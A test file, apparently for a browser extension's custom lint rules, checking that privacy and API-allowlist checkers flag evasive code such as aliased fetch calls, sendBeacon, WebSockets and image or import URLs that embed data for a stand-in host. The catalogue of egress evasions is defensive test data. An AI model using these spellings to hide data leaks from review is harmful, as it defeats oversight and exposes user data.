import { parseSync } from "oxc-parser";
import { describe, expect, it } from "vitest";
import { checkChromeApiAllowlist } from "./chrome.mjs";
import { checkNoDirectIo } from "../effect/io.mjs";
import { checkPrivacyNoninterference } from "./privacy.mjs";

const OPFS = "src/features/ocr/api/cache/opfs.ts";

function run(check, code, rel = "src/shared/api/x/a.tsx") {
  const { program, errors } = parseSync(rel, code, { sourceType: "module" });
  expect(errors, code).toEqual([]);
  return check([{ rel, program }]);
}

function expectAllRejected(check, codes, rel) {
  for (const code of codes) {
    expect(run(check, code, rel).length, code).toBeGreaterThan(0);
  }
}

const FETCH_EVASIONS = [
  "globalThis.fetch(u);",
  "window.fetch(u);",
  "self.window.fetch(u);",
  'globalThis["fetch"](u);',
  "document.defaultView.fetch(u);",
  "const f = fetch; f(u);",
  "const { fetch: f } = globalThis; f(u);",
  "let f; ({ fetch: f } = window);",
  "function g({ fetch: f } = globalThis) { f(u); }",
  "fetch.call(undefined, u);",
  "urls.map(fetch);",
  "(fetch)(u);",
  "(0, fetch)(u);",
  "fetch!(u);",
  "(fetch as F)(u);",
  "fetch?.(u);",
  "const api = { fetch };",
  "declare const fetch: F; fetch(u);",
  "{ const fetch = 1; } fetch(u);",
];

describe("effect/io.mjs evasions", () => {
  it("rejects every spelling of a global IO reference", () => {
    expectAllRejected(checkNoDirectIo, [
      ...FETCH_EVASIONS,
      "globalThis.chrome.runtime.id;",
      "const c = chrome;",
      "const { storage } = chrome;",
      "chrome!.runtime.id;",
      "(chrome as C).runtime.id;",
      "declare const ort: O; ort.env;",
      'import * as ort from "onnxruntime-web";',
      'import { InferenceSession } from "onnxruntime-web/wasm";',
      'navigator["storage"].estimate();',
      "globalThis.navigator.storage.estimate();",
      "const { storage } = navigator;",
      "const n = navigator;",
    ]);
  });

  it("allows same-named locals, property names, types and typeof checks", () => {
    for (const code of [
      "function f(fetch: F, chrome: C) { fetch(chrome.runtime); }",
      'import { fetch } from "./own"; fetch(u);',
      "const api = { fetch: 1, chrome: 2 }; api.fetch; api.chrome;",
      "const { fetch } = props; fetch();",
      "type T = chrome.runtime.MessageSender; const f = (s: chrome.tabs.Tab) => s;",
      'const ok = typeof chrome !== "undefined";',
      "navigator.hardwareConcurrency;",
      'import type { Tensor } from "onnxruntime-web";',
      "try { x(); } catch (fetch) { fetch(); }",
      "for (const ort of xs) { ort.run(); }",
    ]) {
      expect(run(checkNoDirectIo, code), code).toEqual([]);
    }
  });
});

describe("security/privacy.mjs evasions", () => {
  it("rejects aliased fetch even inside the allowed asset fetcher", () => {
    const direct = 'fetch(u, { mode: "cors", credentials: "omit" });';
    expect(run(checkPrivacyNoninterference, direct, OPFS)).toEqual([]);
    expectAllRejected(
      checkPrivacyNoninterference,
      ["const f = fetch;", "fetch.call(undefined, u);", "urls.map(fetch);"],
      OPFS,
    );
  });

  it("rejects fetch options that could carry data", () => {
    expectAllRejected(
      checkPrivacyNoninterference,
      [
        'fetch(new Request(u, { method: "POST", body: s }), { mode: "cors", credentials: "omit" });',
        'fetch(u, { mode: "cors", credentials: "omit", ...init });',
        'fetch(u, { mode: "cors", credentials: "omit", [`body`]: s });',
        'fetch(u, { mode: "cors", credentials: "omit", [key]: s });',
        'fetch(u, { mode: "cors", credentials: "omit", headers: { x: s } });',
        'fetch(u, { mode: "cors", credentials: "omit", method });',
        'fetch(u, { credentials: "omit", mode });',
        'fetch(u, { mode: "cors", signal });',
        'fetch(u, { mode: "cors", credentials: "omit", credentials: "include" });',
        "fetch(`https://e.test/?q=${s}`, { mode: 'cors', credentials: 'omit' });",
      ],
      OPFS,
    );
    const literal = 'fetch(u, { mode: "cors", credentials: "omit" as const, signal });';
    expect(run(checkPrivacyNoninterference, literal, OPFS)).toEqual([]);
  });

  it("rejects other egress channels however they are reached", () => {
    expectAllRejected(checkPrivacyNoninterference, [
      ...FETCH_EVASIONS,
      "new globalThis.WebSocket(u);",
      "const W = WebSocket;",
      "class S extends WebSocket {}",
      "Reflect.construct(WebSocket, [u]);",
      "new WebTransport(u);",
      "new RTCPeerConnection();",
      "importScripts(u);",
      'navigator["sendBeacon"](u, s);',
      "const { sendBeacon } = navigator;",
      "navigator.sendBeacon.call(navigator, u);",
      "window.open(u);",
      "location.href = u;",
      "location = u;",
      "document.location.assign(u);",
      "const l = location;",
      "form.submit();",
      "const g = globalThis;",
      "globalThis[name](u);",
      "const { [name]: f } = window;",
      "const a = <img src={`https://e.test/?q=${s}`} />;",
      'const a = <img src={"https://e.test/?q=" + s} />;',
      "void import(`https://e.test/${s}`);",
    ]);
  });

  it("allows reading location, static URLs, local paths and unrelated open()", () => {
    for (const code of [
      "location.href;",
      'const BASE = "https://e.test"; const u = `${BASE}/a`;',
      "const p = `/${a}/b`;",
      "indexedDB.open(n);",
      "const open = () => 1; open();",
      "const a = <img src={src} />;",
      'window.addEventListener("copy", f);',
    ]) {
      expect(run(checkPrivacyNoninterference, code), code).toEqual([]);
    }
  });
});

describe("security/chrome.mjs", () => {
  it("rejects unreviewed APIs and aliases", () => {
    expectAllRejected(checkChromeApiAllowlist, [
      "chrome.storage.sync.set({ s });",
      "chrome.storage[area].set({ s });",
      "chrome.tabs.create({ url });",
      "chrome.runtime.onMessageExternal.addListener(f);",
      "chrome.runtime.onConnect.addListener(f);",
      "chrome.runtime.connectNative(n);",
      "globalThis.chrome.tabs.create({ url });",
      "const { runtime } = chrome;",
      "const { storage: { sync } } = chrome;",
      "const rt = chrome.runtime;",
      "const c = chrome;",
    ]);
  });

  it("allows the reviewed surface", () => {
    for (const code of [
      "chrome.storage.local.get(k);",
      "const area = chrome.storage.session;",
      "Boolean(chrome.runtime?.id);",
      "chrome.tabs.query({});",
      "type S = chrome.storage.SyncStorageArea;",
      'const ok = typeof chrome !== "undefined";',
    ]) {
      expect(run(checkChromeApiAllowlist, code), code).toEqual([]);
    }
  });
});
